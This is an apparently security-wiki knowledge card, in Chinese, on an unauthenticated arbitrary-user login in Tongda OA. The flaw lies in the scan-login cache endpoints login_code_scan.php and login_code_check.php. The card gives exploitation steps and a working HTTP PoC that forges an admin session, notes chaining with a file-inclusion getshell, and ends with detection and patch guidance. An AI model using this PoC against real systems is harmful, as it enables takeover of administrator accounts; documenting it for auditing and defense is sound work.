---
id: web-generic-auth-tongda-oa-login-code-scan-check-uid-cache-arbitrary-login
title: 通达OA 第二处前台任意用户登录：未鉴权 login_code_scan.php 用可控 type/uid 写入 CODE_INFO_PC 缓存，login_code_check.php 据此签发任意用户会话
type: scenario
domain: web
path: web/generic/auth
technique: tongda-oa-login-code-scan-cache-uid-session-issuance
tags:
- web
- auth-bypass
- session
- php
- tongda
- oa
- arbitrary-login
- cache
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1186
  verified_at: '2026-12-13T20:34:30+08:00'
  notes: 已对照原文与9张图核对：scan 的 source=pc 分支把可控 codeuid/username/type/uid 写入 CODE_INFO_PC（图07）、check 端 type=confirm 后按 intval uid 查 USER 写登录 SESSION（图05/06）、codeuid 来自 login_code.php（图02）均与原文一致；已修正补丁描述——scan 补丁校验在线会话 P 并签发 OA:authcode:token（图09），logincheck 补丁改为 TOKEN 解出绑定身份且 UID!=0（图08）。原文未标受影响版本，保持为空；第二处成功登录无截图，卡内已注明，PoC 未实测
url: /docs/web/generic/auth/web-generic-auth-tongda-oa-login-code-scan-check-uid-cache-arbitrary-login/
draft: false
kb_aliases:
- 通达OA任意用户登录
- login_code_scan.php
- login_code_check.php
- CODE_INFO_PC
- 扫码登录任意用户
- 通达OA 任意用户登录第二处
---

## 一句话结论

通达OA 的扫码登录流程由两个不校验调用者身份的端点组成：`/general/login_code_scan.php` 接受攻击者可控的 `codeuid`、`type`、`uid`，以 `source=pc` 把 `type=confirm` 与任意 `uid` 写入 `CODE_INFO_PC<login_codeuid>` 缓存；随后 `/ispirit/login_code_check.php?codeuid=<codeuid>` 从 `CODE_LOGIN_PC<codeuid>` 取到 `login_codeuid`、再取 `CODE_INFO_PC<login_codeuid>`，只要 `type == 'confirm'` 就直接用 `intval($code_info['uid'])` 查 USER 表并写入登录 SESSION——未登录攻击者即可把会话伪造成任意用户（默认 UID=1 为 admin）。

## 原理

- **扫码登录链路设计**：二维码接口 `login_code.php` 生成 `codeuid` 并以 120 秒 TTL 缓存 `CODE_LOGIN_PC<codeuid>`；设计上由已登录的手机 App 扫码后调用 `login_code_scan.php` 写入 `CODE_INFO_PC`（含确认用户 `uid` 与 `type`）；PC 端 `login_code_check.php` 轮询确认状态后为 PC 建立登录会话。
- **缺陷一（缓存写入端无认证）**：`login_code_scan.php` 的 `source=pc` 分支只要求 `TD::get_cache("CODE_LOGIN_PC" . $codeuid)` 存在——任何访客都能先从 `login_code.php` 拿到并触发该缓存——随后把 POST 的 `username`、`source`、`type`、`uid` 原样组成数组 `TD::set_cache("CODE_INFO_PC" . $login_codeuid, $CODE_LOGIN, 120)`。攻击者可自行指定 `type=confirm`、`uid=1`。
- **缺陷二（确认端信任缓存内容）**：`login_code_check.php` 取 `$code_info = TD::get_cache("CODE_INFO_PC" . $login_codeuid)` 后，仅判断 `isset($code_info) && is_array($code_info)` 且 `$code_info["type"] == "confirm"`，即执行 `$UID = intval($code_info["uid"])`，按 `SELECT * from USER where UID='$UID'` 取用户并写入 `$_SESSION["LOGIN_UID"]` 等登录态。缓存中的 `uid` 完全由攻击者在上一跳决定，无口令、无用户关系、无设备绑定校验。
- **为什么成立**：扫码登录把“用户在手机端确认”的信任放进了服务端缓存，而缓存写入端点没有认证，缓存键又挂在公开可得的 `codeuid` 上，整条信任链完全可由攻击者驱动。
- **与第一处 `logincheck_code.php` 的区别**：第一处直接信任 POST 的 `UID`；本处走“scan 写缓存 → check 读缓存”的两段式，涉及的缓存键（`CODE_LOGIN_PC`/`CODE_INFO_PC`）与修复点不同：补丁在 `login_code_scan.php` 中校验请求携带的在线会话 `P`（查 `user_online` 表 SID，未登录即退出）并由有效会话签发 `OA:authcode:token:<token>`，在 `logincheck_code.php` 中不再信任 POST UID、改为要求 `TOKEN` 并从 redis `OA:authcode:token` 解出绑定身份且校验 `UID != 0`。
- **补丁后的可能绕过方向（文章提出未实现）**：若能找到可控制 `OA:authcode:token:<key>` 键值的缓存写入点，仍可伪造绑定身份；这提示同类“缓存即凭证”设计的通用风险。

## 触发条件

- 目标版本存在上述逻辑（文章未标注版本；以“补丁要求 token 与 UID 绑定”为修复标志）。
- 未登录可访问 `/ispirit/login_code.php`、`/general/login_code_scan.php`、`/ispirit/login_code_check.php`。
- 服务端缓存组件（`TD::get_cache`，案例为 redis）可用，`codeuid` 在 120 秒有效期内。
- 已知目标用户 UID（默认 UID=1 为 admin，其它用户可从通讯录/公开信息获取）。

## 利用步骤

1. `GET /ispirit/login_code.php`，从响应 JSON/二维码中取得 `codeuid`（形如 `{875AEAC5-6E6D-DF69-BBC7-E88E1467A0C0}`），服务端已缓存 `CODE_LOGIN_PC<codeuid>`。
2. 在有效期内 `POST /general/login_code_scan.php`，body 形如 `source=pc&type=confirm&codeuid=<codeuid>&uid=1&username=任意`，把确认态与 UID 写入 `CODE_INFO_PC`。
3. `GET /ispirit/login_code_check.php?codeuid=<codeuid>`，服务端取到 `CODE_INFO_PC`，确认 `type=confirm` 后按 `uid=1` 查询 USER 表并写入登录 SESSION，下发 `PHPSESSID`。
4. 携带该 Cookie 访问 `/pda/main.php` 或 `/general/index.php`，返回管理员主界面即成功。
5. 将 `uid` 换成其它已知用户即可定向冒充；登录后可结合通达OA 其它漏洞继续利用。

## PoC

```http
# 1) 取 codeuid（同时写入 CODE_LOGIN_PC 缓存）
GET /ispirit/login_code.php HTTP/1.1
Host: target

# 2) 未鉴权写入确认态与任意 UID
POST /general/login_code_scan.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

source=pc&type=confirm&codeuid={875AEAC5-6E6D-DF69-BBC7-E88E1467A0C0}&uid=1&username=admin

# 3) 触发会话签发（返回登录态并 Set-Cookie: PHPSESSID=...）
GET /ispirit/login_code_check.php?codeuid={875AEAC5-6E6D-DF69-BBC7-E88E1467A0C0} HTTP/1.1
Host: target

# 4) 以签发的 PHPSESSID 访问，已是 admin
GET /pda/main.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<session>
```

## 变体与关联

- **同产品同漏洞的另一个入口**：[[web-generic-auth-tongda-oa-logincheck-code-uid-arbitrary-login]]（`logincheck_code.php` 直接信任 POST UID 的第一处任意登录；两处修复点与缓存键不同，需分别核查）。
- **组合利用**：[[web-php-file-inclusion-tongda-oa-any-user-login-lfi-getshell]]（任意用户登录获取管理员会话后接文件包含 GetShell）。
- **同类设计缺陷模式**：二维码/扫码登录的 confirm 端点缺少认证、服务端把“缓存中的 uid”直接当已确认身份；审计时关注 `TD::set_cache` 的写入端是否可被未认证请求调用、`check` 端是否只校验流程状态。
- **边界**：补丁版本要求 scan 请求携带有效在线会话凭证、check/logincheck 只接受 `OA:authcode:token` 绑定身份且校验 `UID != 0`，本链失效；缓存服务不可用、端点被移除/WAF 拦截、`codeuid` 过期时不可用；会话若与 IP/UA 绑定，需在相似环境重放。

## 检测与防御

- **检测**：短时间内在无登录状态下依次访问 `login_code.php` → `login_code_scan.php`（含 `type=confirm`、`uid=1` 等参数）→ `login_code_check.php`；同一 IP 对 scan 接口提交多个不同 `uid`；`CODE_INFO_PC` 键在无对应真实扫码事件时被写入；随后出现缺少认证事件的管理员会话。
- **防御**：升级到修复版本；`login_code_scan.php` 必须校验已登录会话/一次性 token，并由服务端确定 `uid`；`login_code_check.php` 只信任 token 绑定的身份并校验非 0；扫码票据一次性、与设备/会话绑定；对扫码流程异常请求做审计告警。
